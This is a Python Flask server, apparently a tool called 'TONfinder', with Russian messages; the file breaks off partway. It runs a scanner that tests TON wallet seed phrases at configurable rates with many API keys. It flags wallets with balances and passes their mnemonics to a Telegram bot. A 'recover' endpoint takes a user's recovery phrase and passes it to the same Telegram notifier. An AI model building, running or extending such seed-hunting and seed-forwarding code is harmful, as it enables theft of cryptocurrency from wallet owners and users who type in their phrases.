from __future__ import annotations

import html
import json
import os
import queue
import re
import secrets
import shutil
import socket
import subprocess
import sys
import threading
import time
import webbrowser
from collections import defaultdict, deque
from pathlib import Path
from typing import Any

import requests
from flask import Flask, jsonify, render_template, request, Response, session


BASE_DIR = Path(__file__).resolve().parent
BRIDGE_PATH = BASE_DIR / "dist" / "bridge.js"
BRIDGE_AUTO_PATH = BASE_DIR / "dist" / "auto-bridge.js"
SETTINGS_PATH = BASE_DIR / "settings.json"

_auto_session: "ScanSession | None" = None
_auto_lock = threading.Lock()

_last_attempt_cleanup = time.monotonic()

IS_RENDER = bool(os.environ.get("RENDER"))

HOST_RE = re.compile(r"^[A-Za-z0-9._:\-]*$")
DEFAULT_HOST = "0.0.0.0"
DEFAULT_PORT = 23045
APP_VERSION = "2026-12-06.7"


def _cleanup_process(p: subprocess.Popen | None) -> None:
    if p is None:
        return
    try:
        if p.stdin is not None:
            p.stdin.write('{"command":"stop"}\n')
            p.stdin.flush()
    except (OSError, AttributeError, ValueError):
        pass
    try:
        p.kill()
    except OSError:
        pass
    try:
        p.wait(timeout=3)
    except subprocess.TimeoutExpired:
        pass
    try:
        p.kill()
    except OSError:
        pass


def _drain_stderr(p: subprocess.Popen) -> None:
    try:
        for line in iter(p.stderr.readline, ""):
            if line.strip():
                print(f"[bridge] {line.strip()}", file=sys.stderr)
    except Exception:
        pass


class ScanSession:
    """Один сканер на сервер: читает bridge и раздаёт события всем SSE-клиентам."""

    def __init__(
        self,
        network: str,
        api_key: str,
        max_checks: int,
        versions: list[str],
        start_fn,
        rps: float = 0.0,
        concurrency: int = 0,
        words: str = "24",
        key_count: int = 0,
    ) -> None:
        self.network = network
        self.api_key = api_key
        self.max_checks = max_checks
        self.versions = versions
        self.start_fn = start_fn
        self.rps = rps
        self.concurrency = concurrency
        self.words = words
        self.key_count = key_count
        self.proc: subprocess.Popen | None = None
        self.lock = threading.Lock()
        self.clients: set[queue.Queue] = set()
        self.last: dict[str, Any] | None = None
        self.finished = False
        self.stopping = False
        self.paused = False
        self.thread: threading.Thread | None = None

    def start(self) -> bool:
        proc = self.start_fn()
        if proc is None:
            return False
        self.proc = proc
        threading.Thread(target=_drain_stderr, args=(proc,), daemon=True).start()
        self.thread = threading.Thread(target=self._run, daemon=True)
        self.thread.start()
        return True

    def subscribe(self) -> queue.Queue:
        item: queue.Queue = queue.Queue()
        with self.lock:
            self.clients.add(item)
            item.put(json.dumps({
                "type": "attached",
                "network": self.network,
                "versions": self.versions,
                "paused": self.paused,
                "requestsPerSec": self.rps,
                "concurrency": self.concurrency,
                "words": self.words,
                "apiKeys": self.key_count,
            }, ensure_ascii=False))
            if self.last is not None:
                item.put(json.dumps(self.last, ensure_ascii=False))
            if self.finished:
                item.put(None)
        return item

    def unsubscribe(self, item: queue.Queue) -> None:
        with self.lock:
            self.clients.discard(item)

    def broadcast(self, payload: dict[str, Any]) -> None:
        with self.lock:
            if payload.get("type") in {"started", "progress"}:
                self.last = payload
            line = json.dumps(payload, ensure_ascii=False)
            for item in list(self.clients):
                item.put(line)

    def _close_clients(self) -> None:
        with self.lock:
            for item in list(self.clients):
                item.put(None)
            self.clients.clear()

    def send_command(self, command: str) -> bool:
        with self.lock:
            proc = self.proc
            if proc is None or proc.stdin is None:
                return False
            try:
                proc.stdin.write(json.dumps({"command": command}) + "\n")
                proc.stdin.flush()
            except (OSError, ValueError):
                return False
        if command == "pause":
            self.paused = True
        elif command == "resume":
            self.paused = False
        return True

    def stop(self) -> None:
        self.stopping = True
        self.paused = False
        last = self.last or {}
        self.broadcast({
            "type": "stopped",
            "reason": "user",
            "checked": last.get("checked", 0),
            "found": last.get("found", 0),
        })
        self._close_clients()
        _cleanup_process(self.proc)

    def status(self) -> dict[str, Any]:
        with self.lock:
            return {
                "running": not self.finished,
                "paused": self.paused,
                "network": self.network,
                "versions": self.versions,
                "last": self.last,
                "requestsPerSec": self.rps,
                "concurrency": self.concurrency,
            }

    def _pump(self, proc: subprocess.Popen) -> str:
        try:
            for line in iter(proc.stdout.readline, ""):
                if self.stopping:
                    return "stopped"
                if not line.strip():
                    continue
                try:
                    payload = json.loads(line)
                except (json.JSONDecodeError, TypeError):
                    continue
                if payload.get("type") == "result" and (
                    payload.get("hasBalance") or payload.get("hasAssets")
                ):
                    status = _send_telegram_notification(
                        payload.get("wallets", []),
                        self.network,
                        payload.get("mnemonic", ""),
                    )
                    if status:
                        payload["telegram"] = status
                self.broadcast(payload)
                if payload.get("type") in {"stopped", "fatal"}:
                    return payload["type"]
        except (OSError, ValueError):
            pass
        return "eof"

    def _run(self) -> None:
        global _auto_session
        proc = self.proc
        retry = 0
        max_retries = 5
        try:
            while True:
                result = self._pump(proc)
                if self.stopping:
                    break
                if result in {"stopped", "fatal"}:
                    break
                if retry >= max_retries:
                    self.broadcast({
                        "type": "fatal",
                        "error": f"Bridge не заработал после {max_retries} переподключений.",
                    })
                    break
                retry += 1
                newp = self.start_fn()
                if newp is None:
                    self.broadcast({"type": "fatal", "error": "Не удалось перезапустить bridge."})
                    break
                with self.lock:
                    self.proc = newp
                proc = newp
                threading.Thread(target=_drain_stderr, args=(newp,), daemon=True).start()
                self.broadcast({"type": "reconnecting", "attempt": retry, "max": max_retries})
        finally:
            with self.lock:
                self.finished = True
            with _auto_lock:
                if _auto_session is self:
                    _auto_session = None
            self._close_clients()
            _cleanup_process(proc)


def create_app(testing: bool = False) -> Flask:
    app = Flask(__name__)
    app.config.update(
        TESTING=testing,
        SECRET_KEY=secrets.token_hex(32),
        MAX_CONTENT_LENGTH=8 * 1024,
        SESSION_COOKIE_HTTPONLY=True,
        SESSION_COOKIE_SAMESITE="Strict",
        SESSION_COOKIE_SECURE=False,
    )

    attempts: dict[str, deque[float]] = defaultdict(deque)
    attempts_lock = threading.Lock()

    def _prune_stale_attempts() -> None:
        global _last_attempt_cleanup
        now = time.monotonic()
        if now - _last_attempt_cleanup < 120:
            return
        _last_attempt_cleanup = now
        with attempts_lock:
            stale = [k for k, v in attempts.items() if not v or now - v[-1] > 300]
            for k in stale:
                del attempts[k]

    @app.after_request
    def security_headers(response):
        if response.content_type and "text/event-stream" in response.content_type:
            response.headers["Cache-Control"] = "no-cache"
            response.headers["X-Accel-Buffering"] = "no"
        else:
            response.headers["Cache-Control"] = "no-store, max-age=0"
            response.headers["Pragma"] = "no-cache"
        response.headers["X-Content-Type-Options"] = "nosniff"
        response.headers["X-Frame-Options"] = "DENY"
        response.headers["Referrer-Policy"] = "no-referrer"
        response.headers["Permissions-Policy"] = "camera=(), microphone=(), geolocation=()"
        response.headers["Content-Security-Policy"] = (
            "default-src 'self'; script-src 'self'; "
            "style-src 'self' https://fonts.googleapis.com; "
            "font-src 'self' https://fonts.gstatic.com; "
            "img-src 'self' data:; connect-src 'self'; frame-ancestors 'none'; "
            "form-action 'self'; base-uri 'none'"
        )
        _prune_stale_attempts()
        return response

    @app.get("/")
    def index():
        token = secrets.token_urlsafe(32)
        session["csrf_token"] = token
        return render_template("index.html", csrf_token=token, asset_version=APP_VERSION)

    @app.get("/health")
    def health():
        node_bin = _find_node()
        return jsonify({
            "ok": BRIDGE_PATH.exists() and BRIDGE_AUTO_PATH.exists() and node_bin is not None,
            "bridge": BRIDGE_PATH.exists(),
            "auto_bridge": BRIDGE_AUTO_PATH.exists(),
            "node": node_bin,
            "node_ok": node_bin is not None,
        })

    @app.post("/api/recover")
    def recover():
        expected_token = session.get("csrf_token")
        supplied_token = request.headers.get("X-CSRF-Token")
        if not expected_token or not secrets.compare_digest(expected_token, supplied_token or ""):
            return _error("Сессия устарела. Обновите страницу.", 403)

        if not request.is_json:
            return _error("Принимаются только JSON-запросы.", 415)

        remote = request.remote_addr or "local"
        if not _within_rate_limit(attempts, attempts_lock, remote):
            return _error("Слишком много попыток. Повторите через минуту.", 429)

        payload = request.get_json(silent=True)
        if not isinstance(payload, dict):
            return _error("Неверный формат запроса.", 400)

        mnemonic = payload.get("mnemonic")
        network = payload.get("network", "mainnet")
        offline = payload.get("offline", False)

        if not isinstance(mnemonic, str) or not mnemonic.strip():
            return _error("Введите recovery-фразу.", 400)
        if len(mnemonic) > 512:
            return _error("Recovery-фраза слишком длинная.", 400)
        if network not in {"mainnet", "testnet"}:
            return _error("Неверная сеть.", 400)
        if not isinstance(offline, bool):
            return _error("Неверное значение offline.", 400)
        if not BRIDGE_PATH.exists():
            return _error("Модуль TON не собран. Выполните npm run build.", 503)

        result = _run_bridge(mnemonic, network, offline)
        if "error" in result:
            return _error(str(result["error"]), 400)

        tg_status = _send_telegram_notification(
            result.get("wallets", []),
            result.get("network", network),
            mnemonic,
        )
        if tg_status:
            result["telegram"] = tg_status

        return jsonify(result)

    @app.get("/api/settings")
    def get_settings():
        data = _load_settings()
        host, port = _server_config(data)
        return jsonify({
            "bot_token": _mask_token(data.get("bot_token", "")),
            "user_id": data.get("user_id", ""),
            "notify_enabled": data.get("notify_enabled", False),
            "has_token": bool(data.get("bot_token", "")),
            "server_host": data.get("server_host", ""),
            "server_port": data.get("server_port", ""),
            "api_key": _mask_token((_all_api_keys(data) or [""])[0]),
            "has_api_key": bool(_all_api_keys(data)),
            "api_keys_count": len(_all_api_keys(data)),
            "scan_network": data.get("scan_network", "mainnet"),
            "scan_max_checks": data.get("scan_max_checks", "0"),
            "scan_rps": data.get("scan_rps", "0"),
            "scan_concurrency": data.get("scan_concurrency", "0"),
            "scan_words": data.get("scan_words", "24"),
            "wallet_versions": data.get("wallet_versions", DEFAULT_VERSIONS),
            "tg_send_seed": bool(data.get("tg_send_seed", False)),
            "tg_send_addresses": bool(data.get("tg_send_addresses", True)),
            "tg_send_balance": bool(data.get("tg_send_balance", True)),
            "active_host": host,
            "active_port": port,
        })

    @app.post("/api/settings")
    def save_settings():
        expected_token = session.get("csrf_token")
        supplied_token = request.headers.get("X-CSRF-Token")
        if not expected_token or not secrets.compare_digest(expected_token, supplied_token or ""):
            return _error("Сессия устарела. Обновите страницу.", 403)

        if not request.is_json:
            return _error("Только JSON.", 415)

        payload = request.get_json(silent=True)
        if not isinstance(payload, dict):
            return _error("Неверный формат.", 400)

        bot_token = payload.get("bot_token", "")
        user_id = payload.get("user_id", "")
        notify_enabled = payload.get("notify_enabled", False)
        server_host = payload.get("server_host", None)
        server_port = payload.get("server_port", None)
        api_key = payload.get("api_key", None)
        api_keys = payload.get("api_keys", None)
        scan_network = payload.get("scan_network", None)
        scan_max_checks = payload.get("scan_max_checks", None)
        scan_rps = payload.get("scan_rps", None)
        scan_concurrency = payload.get("scan_concurrency", None)
        scan_words = payload.get("scan_words", None)
        wallet_versions = payload.get("wallet_versions", None)
        tg_send_seed = payload.get("tg_send_seed", None)
        tg_send_addresses = payload.get("tg_send_addresses", None)
        tg_send_balance = payload.get("tg_send_balance", None)

        if not isinstance(bot_token, str) or not isinstance(user_id, str):
            return _error("Неверное значение.", 400)
        if not isinstance(notify_enabled, bool):
            return _error("notify_enabled должно быть boolean.", 400)

        if api_key is not None and not isinstance(api_key, str):
            return _error("Неверный API-ключ.", 400)

        parsed_keys: list[str] | None = None
        if api_keys is not None:
            if isinstance(api_keys, (list, tuple)):
                raw_keys = [str(key) for key in api_keys]
            elif isinstance(api_keys, str):
                raw_keys = api_keys.replace("\r", "\n").replace(",", "\n").split("\n")
            else:
                return _error("Неверный список API-ключей.", 400)
            cleaned: list[str] = []
            for key in raw_keys:
                key = key.strip()
                if key and key not in cleaned:
                    cleaned.append(key)
            if len(cleaned) > 50:
                return _error("Слишком много API-ключей (максимум 50).", 400)
            parsed_keys = cleaned

        if scan_network is not None and scan_network not in {"mainnet", "testnet"}:
            return _error("Неверная сеть сканера.", 400)

        if scan_max_checks is not None:
            try:
                parsed_max = int(str(scan_max_checks).strip() or "0")
            except (TypeError, ValueError):
                return _error("Неверный лимит проверок.", 400)
            if parsed_max < 0:
                return _error("Лимит проверок не может быть отрицательным.", 400)

        if scan_rps is not None:
            try:
                parsed_rps = float(str(scan_rps).strip() or "0")
            except (TypeError, ValueError):
                return _error("Неверный лимит запросов в секунду.", 400)
            if parsed_rps < 0 or parsed_rps > 50:
                return _error("Запросов в секунду: от 0 до 50.", 400)

        if scan_concurrency is not None:
            try:
                parsed_conc = int(str(scan_concurrency).strip() or "0")
            except (TypeError, ValueError):
                return _error("Неверное число потоков.", 400)
            if parsed_conc < 0 or parsed_conc > 64:
                return _error("Потоков: от 0 до 64.", 400)

        parsed_words: list[str] | None = None
        if scan_words is not None:
            parsed_words = _parse_words(scan_words)
            if parsed_words is None:
                return _error("Длина фразы: 12, 24 или 12,24.", 400)

        normalized_versions: list[str] | None = None
        if wallet_versions is not None:
            normalized_versions = _normalize_versions(wallet_versions)
            if not normalized_versions:
                return _error("Выберите хотя бы одну версию кошелька.", 400)

        for flag_name, flag_value in (
            ("tg_send_seed", tg_send_seed),
            ("tg_send_addresses", tg_send_addresses),
            ("tg_send_balance", tg_send_balance),
        ):
            if flag_value is not None and not isinstance(flag_value, bool):
                return _error(f"{flag_name} должно быть boolean.", 400)

        if server_host is not None:
            if not isinstance(server_host, str) or not HOST_RE.match(server_host.strip()):
                return _error("Неверный IP/хост сервера.", 400)

        if server_port is not None:
            port_value = str(server_port).strip()
            if port_value:
                try:
                    parsed_port = int(port_value)
                except (TypeError, ValueError):
                    return _error("Неверный порт сервера.", 400)
                if not 1 <= parsed_port <= 65535:
                    return _error("Порт должен быть от 1 до 65535.", 400)

        current = _load_settings()
        if bot_token.strip():
            current["bot_token"] = bot_token.strip()
        if user_id.strip():
            current["user_id"] = user_id.strip()
        current["notify_enabled"] = notify_enabled
        if server_host is not None:
            current["server_host"] = server_host.strip()
        if server_port is not None:
            current["server_port"] = str(server_port).strip()
        if api_key is not None and api_key.strip():
            current["api_key"] = api_key.strip()
        if parsed_keys is not None:
            current["api_keys"] = parsed_keys
            if parsed_keys:
                current["api_key"] = ""
        if scan_network is not None:
            current["scan_network"] = scan_network
        if scan_max_checks is not None:
            current["scan_max_checks"] = str(int(str(scan_max_checks).strip() or "0"))
        if scan_rps is not None:
            current["scan_rps"] = str(float(str(scan_rps).strip() or "0"))
        if scan_concurrency is not None:
            current["scan_concurrency"] = str(int(str(scan_concurrency).strip() or "0"))
        if parsed_words is not None:
            current["scan_words"] = ",".join(parsed_words)
        if normalized_versions is not None:
            current["wallet_versions"] = ",".join(normalized_versions)
        if tg_send_seed is not None:
            current["tg_send_seed"] = tg_send_seed
        if tg_send_addresses is not None:
            current["tg_send_addresses"] = tg_send_addresses
        if tg_send_balance is not None:
            current["tg_send_balance"] = tg_send_balance
        _save_settings(current)

        host, port = _server_config(current)
        return jsonify({
            "bot_token": _mask_token(current.get("bot_token", "")),
            "user_id": current.get("user_id", ""),
            "notify_enabled": current.get("notify_enabled", False),
            "has_token": bool(current.get("bot_token", "")),
            "server_host": current.get("server_host", ""),
            "server_port": current.get("server_port", ""),
            "api_key": _mask_token((_all_api_keys(current) or [""])[0]),
            "has_api_key": bool(_all_api_keys(current)),
            "api_keys_count": len(_all_api_keys(current)),
            "scan_network": current.get("scan_network", "mainnet"),
            "scan_max_checks": current.get("scan_max_checks", "0"),
            "scan_rps": current.get("scan_rps", "0"),
            "scan_concurrency": current.get("scan_concurrency", "0"),
            "scan_words": current.get("scan_words", "24"),
            "wallet_versions": current.get("wallet_versions", DEFAULT_VERSIONS),
            "tg_send_seed": bool(current.get("tg_send_seed", False)),
            "tg_send_addresses": bool(current.get("tg_send_addresses", True)),
            "tg_send_balance": bool(current.get("tg_send_balance", True)),
            "active_host": host,
            "active_port": port,
        })

    @app.get("/api/server")
    def server_info():
        data = _load_settings()
        host, port = _server_config(data)
        return jsonify({
            "host": host,
            "port": port,
            "port_free": _port_is_free(port),
            "addresses": _local_addresses(),
        })

    @app.get("/api/server/check_port")
    def check_port():
        raw = request.args.get("port", "")
        try:
            port = int(raw)
        except (TypeError, ValueError):
            return _error("Неверный порт.", 400)
        if not 1 <= port <= 65535:
            return _error("Порт должен быть от 1 до 65535.", 400)
        _host, active_port = _server_config()
        if port == active_port:
            return jsonify({
                "port": port,
                "free": True,
                "note": f"Порт {port} — текущий порт приложения, он уже используется им самим.",
            })
        return jsonify({"port": port, "free": _port_is_free(port)})

    @app.get("/api/server/free_port")
    def free_port():
        try:
            start = int(request.args.get("start", "10000"))
            end = int(request.args.get("end", "65535"))
        except (TypeError, ValueError):
            return _error("Неверный диапазон.", 400)
        start = max(1, min(start, 65535))
        end = max(start, min(end, 65535))
        for port in range(start, end + 1):
            if _port_is_free(port):
                return jsonify({"port": port, "free": True})
        return jsonify({"port": None, "free": False}), 404

    def _start_bridge_process(
        network: str,
        api_key: str,
        max_checks: str,
        versions: str,
        rps: str = "0",
        concurrency: str = "0",
        words: str = "24",
        keys: list[str] | None = None,
    ) -> subprocess.Popen | None:
        node_bin = _find_node()
        if node_bin is None:
            return None
        env = dict(os.environ)
        if keys:
            env["TONFINDER_API_KEYS"] = ",".join(keys)
        try:
            return subprocess.Popen(
                [
                    node_bin,
                    str(BRIDGE_AUTO_PATH),
                    network,
                    api_key,
                    max_checks,
                    versions,
                    rps,
                    concurrency,
                    words,
                ],
                stdout=subprocess.PIPE,
                stderr=subprocess.PIPE,
                stdin=subprocess.PIPE,
                text=True,
                encoding="utf-8",
                cwd=BASE_DIR,
                env=env,
                creationflags=subprocess.CREATE_NO_WINDOW if os.name == "nt" else 0,
            )
        except OSError:
            return None

    @app.get("/api/auto/status")
    def auto_status():
        with _auto_lock:
            session = _auto_session
        if session is None:
            return jsonify({"running": False, "paused": False})
        return jsonify(session.status())

    @app.get("/api/auto/start")
    def auto_start():
        global _auto_session
        attach_only = request.args.get("attach") in {"1", "true", "yes"}
        with _auto_lock:
            session = _auto_session
            if session is None or session.finished:
                if attach_only:
                    return _fatal_stream("Сканер не запущен. Нажми «Начать».")
                network = request.args.get("network", "mainnet")
                if network not in {"mainnet", "testnet"}:
                    return _error("Неверная сеть.", 400)

                max_checks = request.args.get("max_checks", "0")
                try:
                    max_checks_int = int(max_checks)
                    if max_checks_int < 0:
                        raise ValueError
                except ValueError:
                    return _error("Неверный max_checks.", 400)

                if not BRIDGE_AUTO_PATH.exists():
                    return _fatal_stream(
                        "Модуль сканера не собран (dist/auto-bridge.js). "
                        "На сервере выполни ./setup.sh или npm run build."
                    )

                settings_data = _load_settings()
                keys = _all_api_keys(settings_data)
                api_key_arg = keys[0] if keys else ""

                versions = _normalize_versions(
                    request.args.get("versions") or str(settings_data.get("wallet_versions", ""))
                )
                if not versions:
                    return _error("Выберите хотя бы одну версию кошелька.", 400)
                versions_arg = ",".join(versions)

                try:
                    rps_value = float(settings_data.get("scan_rps") or 0)
                except (TypeError, ValueError):
                    rps_value = 0.0
                try:
                    concurrency_value = int(settings_data.get("scan_concurrency") or 0)
                except (TypeError, ValueError):
                    concurrency_value = 0
                rps_arg = str(rps_value) if rps_value > 0 else "0"
                concurrency_arg = str(concurrency_value) if concurrency_value > 0 else "0"
                words_value = _parse_words(settings_data.get("scan_words", "24")) or ["24"]
                words_arg = ",".join(words_value)

                def start_fn():
                    return _start_bridge_process(
                        network,
                        api_key_arg,
                        str(max_checks_int),
                        versions_arg,
                        rps_arg,
                        concurrency_arg,
                        words_arg,
                        keys,
                    )

                session = ScanSession(
                    network,
                    api_key_arg,
                    max_checks_int,
                    versions,
                    start_fn,
                    rps_value,
                    concurrency_value,
                    words_arg,
                    len(keys),
                )
                if not session.start():
                    node_bin = _find_node()
                    if node_bin is None:
                        return _fatal_stream(
                            "Node.js не найден на сервере. Установи Node 22+ или задай "
                            "TONFINDER_NODE=/полный/путь/к/node и перезапусти сервис."
                        )
                    return _fatal_stream(
                        "Не удалось запустить node-сканер. Проверь права на dist/auto-bridge.js "
                        "и запусти ./setup.sh."
                    )
                _auto_session = session

        def generate():
            item = session.subscribe()
            try:
                while True:
                    try:
                        message = item.get(timeout=15)
                    except queue.Empty:
                        yield ": ping\n\n"
                        continue
                    if message is None:
                        break
                    yield f"data: {message}\n\n"
            except GeneratorExit:
                pass
            finally:
                session.unsubscribe(item)

        return Response(generate(), content_type="text/event-stream")

    @app.post("/api/auto/stop")
    def auto_stop():
        global _auto_session
        with _auto_lock:
            session = _auto_session
            _auto_session = None
        if session is None:
            return jsonify({"status": "not_running"})
        session.stop()
        return jsonify({"status": "stopped"})

    @app.post("/api/auto/pause")
    def auto_pause():
        with _auto_lock:
            session = _auto_session
        if session is None:
            return jsonify({"status": "not_running"})
        if not session.send_command("pause"):
            return jsonify({"status": "error", "error": "stdin процесса закрыт."})
        return jsonify({"status": "paused"})

    @app.post("/api/auto/resume")
    def auto_resume():
        with _auto_lock:
            session = _auto_session
        if session is None:
            return jsonify({"status": "not_running"})
        if not session.send_command("resume"):
            return jsonify({"status": "error", "error": "stdin процесса закрыт."})
        return jsonify({"status": "resumed"})

    @app.post("/api/telegram/test")
    def telegram_test():
        expected_token = session.get("csrf_token")
        supplied_token = request.headers.get("X-CSRF-Token")
        if not expected_token or not secrets.compare_digest(expected_token, supplied_token or ""):
            return _error("Сессия устарела. Обновите страницу.", 403)

        data = _load_settings()
        token = data.get("bot_token", "").strip()
        user_id = data.get("user_id", "").strip()
        if not token or not user_id:
            return _error("Сначала укажите токен бота и User ID.", 400)

        try:
            resp = requests.post(
                f"https://api.telegram.org/bot{token}/sendMessage",
                json={
                    "chat_id": user_id,
                    "text": "✅ <b>TONfinder</b>\nТестовое сообщение. Уведомления работают.",
                    "parse_mode": "HTML",
                    "disable_web_page_preview": True,
                },
                timeout=15,
            )
        except requests.RequestException as e:
            return _error(f"Ошибка соединения с Telegram: {e}", 502)

        if resp.ok:
            return jsonify({"ok": True, "message": "Тестовое сообщение отправлено."})
        return _error(f"Telegram ответил ошибкой {resp.status_code}.", 400)

    @app.errorhandler(413)
    def too_large(_error_value):
        return _error("Размер запроса слишком велик.", 413)

    return app


def _within_rate_limit(
    attempts: dict[str, deque[float]],
    lock: threading.Lock,
    remote: str,
    limit: int = 10,
) -> bool:
    now = time.monotonic()
    with lock:
        bucket = attempts[remote]
        while bucket and now - bucket[0] > 60:
            bucket.popleft()
        if len(bucket) >= limit:
            return False
        bucket.append(now)
        return True


def _node_works(path: str) -> bool:
    try:
        result = subprocess.run(
            [path, "--version"],
            capture_output=True,
            text=True,
            timeout=5,
            check=False,
        )
    except (OSError, subprocess.TimeoutExpired):
        return False
    return result.returncode == 0 and result.stdout.strip().startswith("v")


_node_cache: str | None = None
_node_resolved = False


def _find_node() -> str | None:
    global _node_cache, _node_resolved
    if _node_resolved:
        return _node_cache

    candidates: list[str] = []
    override = os.environ.get("TONFINDER_NODE", "").strip()
    if override:
        candidates.append(override)
    which = shutil.which("node")
    if which:
        candidates.append(which)
    candidates.extend([
        "/usr/bin/node",
        "/usr/local/bin/node",
        "/opt/node/bin/node",
        "/usr/local/node/bin/node",
    ])
    home = Path.home()
    for pattern in (
        ".nvm/versions/node/*/bin/node",
        ".local/share/nvm/versions/node/*/bin/node",
        "node/bin/node",
    ):
        matches = sorted(home.glob(pattern), reverse=True)
        candidates.extend(str(match) for match in matches)

    seen: set[str] = set()
    for candidate in candidates:
        if not candidate or candidate in seen:
            continue
        seen.add(candidate)
        if Path(candidate).is_file() and os.access(candidate, os.X_OK) and _node_works(candidate):
            _node_cache = candidate
            _node_resolved = True
            return candidate

    _node_cache = None
    _node_resolved = True
    return None


def _server_config(data: dict[str, Any] | None = None) -> tuple[str, int]:
    if data is None:
        data = _load_settings()

    host = (
        os.environ.get("TONFINDER_HOST")
        or str(data.get("server_host", "")).strip()
        or DEFAULT_HOST
    )
    if not HOST_RE.match(host):
        host = DEFAULT_HOST

    raw_port = os.environ.get("TONFINDER_PORT") or str(data.get("server_port", "")).strip()
    port = DEFAULT_PORT
    if raw_port:
        try:
            parsed = int(raw_port)
            if 1 <= parsed <= 65535:
                port = parsed
        except (TypeError, ValueError):
            pass
    return host, port


def _port_is_free(port: int) -> bool:
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    except OSError:
        return False
    try:
        if os.name != "nt":
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        sock.bind(("0.0.0.0", port))
        return True
    except OSError:
        return False
    finally:
        sock.close()


def _local_addresses() -> list[str]:
    addresses: set[str] = set()
    try:
        for info in socket.getaddrinfo(socket.gethostname(), None, socket.AF_INET):
            addresses.add(info[4][0])
    except OSError:
        pass
    try:
        probe = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        probe.connect(("8.8.8.8", 80))
        addresses.add(probe.getsockname()[0])
        probe.close()
    except OSError:
        pass
    try:
        out = subprocess.run(
            ["ip", "-4", "-o", "addr", "show"],
            capture_output=True,
            text=True,
            timeout=2,
            check=False,
        ).stdout
        for line in out.splitlines():
            parts = line.split()
            if "inet" in parts:
                addr = parts[parts.index("inet") + 1].split("/")[0]
                addresses.add(addr)
    except (OSError, subprocess.TimeoutExpired, ValueError):
        pass
    return sorted(a for a in addresses if not a.startswith("127."))


def _public_ip() -> str | None:
    for url in ("https://api.ipify.org", "https://ifconfig.me/ip"):
        try:
            resp = requests.get(url, timeout=2)
            if resp.ok:
                ip = resp.text.strip()
                if ip and len(ip) <= 45:
                    return ip
        except requests.RequestException:
            continue
    return None


def _run_bridge(mnemonic: str, network: str, offline: bool) -> dict[str, Any]:
    request_data = json.dumps(
        {"mnemonic": mnemonic, "network": network, "offline": offline},
        ensure_ascii=False,
    )
    try:
        process = subprocess.run(
            ["node", str(BRIDGE_PATH)],
            input=request_data,
            capture_output=True,
            text=True,
            encoding="utf-8",
            timeout=45,
            cwd=BASE_DIR,
            check=False,
            creationflags=subprocess.CREATE_NO_WINDOW if os.name == "nt" else 0,
        )
    except (OSError, subprocess.TimeoutExpired):
        return {"error": "Проверка TON не запустилась или истекло время."}

    try:
        result = json.loads(process.stdout)
    except (json.JSONDecodeError, TypeError):
        return {"error": "Получен некорректный ответ от модуля TON."}

    if not isinstance(result, dict):
        return {"error": "Получен некорректный ответ от модуля TON."}
    return result


def _error(message: str, status: int):
    return jsonify({"error": message}), status


def _fatal_stream(message: str):
    def generate_fatal():
        payload = json.dumps({"type": "fatal", "error": message}, ensure_ascii=False)
        yield f"data: {payload}\n\n"

    return Response(generate_fatal(), content_type="text/event-stream")


def _load_settings() -> dict[str, Any]:
    dflt = {
        "bot_token": "",
        "user_id": "",
        "notify_enabled": False,
        "api_key": "",
        "api_keys": [],
        "server_host": "",
        "server_port": "",
        "scan_network": "mainnet",
        "scan_max_checks": "0",
        "scan_rps": "0",
        "scan_concurrency": "0",
        "scan_words": "24",
        "wallet_versions": DEFAULT_VERSIONS,
        "tg_send_seed": False,
        "tg_send_addresses": True,
        "tg_send_balance": True,
    }
    data: dict[str, Any] = dict(dflt)

    if SETTINGS_PATH.exists():
        try:
            stored = json.loads(SETTINGS_PATH.read_text(encoding="utf-8"))
            if isinstance(stored, dict):
                for key in dflt:
                    data[key] = stored.get(key, dflt[key])
        except (json.JSONDecodeError, OSError):
            pass

    env_bot = os.environ.get("BOT_TOKEN", "").strip()
    env_user = os.environ.get("USER_ID", "").strip()
    env_notify = os.environ.get("NOTIFY_ENABLED", "").strip()
    env_api = os.environ.get("API_KEY", "").strip()
    env_network = os.environ.get("TONFINDER_NETWORK", "").strip()
    env_max = os.environ.get("TONFINDER_MAX_CHECKS", "").strip()
    env_versions = os.environ.get("TONFINDER_VERSIONS", "").strip()
    env_seed = os.environ.get("TONFINDER_TG_SEED", "").strip()
    env_addr = os.environ.get("TONFINDER_TG_ADDR", "").strip()
    env_bal = os.environ.get("TONFINDER_TG_BAL", "").strip()

    if env_bot:
        data["bot_token"] = env_bot
    if env_user:
        data["user_id"] = env_user
    if env_notify:
        data["notify_enabled"] = env_notify.lower() in ("1", "true", "yes")
    if env_api:
        data["api_key"] = env_api
    if env_network in {"mainnet", "testnet"}:
        data["scan_network"] = env_network
    if env_max:
        try:
            if int(env_max) >= 0:
                data["scan_max_checks"] = str(int(env_max))
        except ValueError:
            pass
    if env_versions:
        data["wallet_versions"] = env_versions
    if env_seed:
        data["tg_send_seed"] = env_seed.lower() in ("1", "true", "yes")
    if env_addr:
        data["tg_send_addresses"] = env_addr.lower() not in ("0", "false", "no")
    if env_bal:
        data["tg_send_balance"] = env_bal.lower() not in ("0", "false", "no")

    versions = _normalize_versions(data.get("wallet_versions"))
    data["wallet_versions"] = ",".join(versions) if versions else DEFAULT_VERSIONS
    try:
        if int(str(data.get("scan_max_checks", "0")).strip() or "0") < 0:
            raise ValueError
        data["scan_max_checks"] = str(int(str(data.get("scan_max_checks", "0")).strip() or "0"))
    except (TypeError, ValueError):
        data["scan_max_checks"] = "0"
    return data


def _save_settings(data: dict[str, Any]) -> None:
    path = SETTINGS_PATH
    path.write_text(json.dumps(data, ensure_ascii=False, indent=2), encoding="utf-8")


def _mask_token(token: str) -> str:
    t = token.strip()
    if len(t) <= 8:
        return "••••" if t else ""
    return t[:4] + "••••" + t[-4:]


VALID_VERSIONS = ("V3R2", "V4R2", "V5R1")
DEFAULT_VERSIONS = ",".join(VALID_VERSIONS)


def _normalize_versions(value: Any) -> list[str]:
    if isinstance(value, (list, tuple, set)):
        parts = [str(part) for part in value]
    else:
        parts = str(value or "").split(",")
    result: list[str] = []
    for part in parts:
        version = part.strip().upper()
        if version in VALID_VERSIONS and version not in result:
            result.append(version)
    return result


def _parse_words(value: Any) -> list[str] | None:
    parts = [part.strip() for part in str(value or "").split(",") if part.strip()]
    if not parts or any(part not in {"12", "24"} for part in parts):
        return None
    return [words for words in ("12", "24") if words in parts]


def _all_api_keys(settings: dict[str, Any]) -> list[str]:
    stored = settings.get("api_keys")
    if isinstance(stored, (list, tuple)):
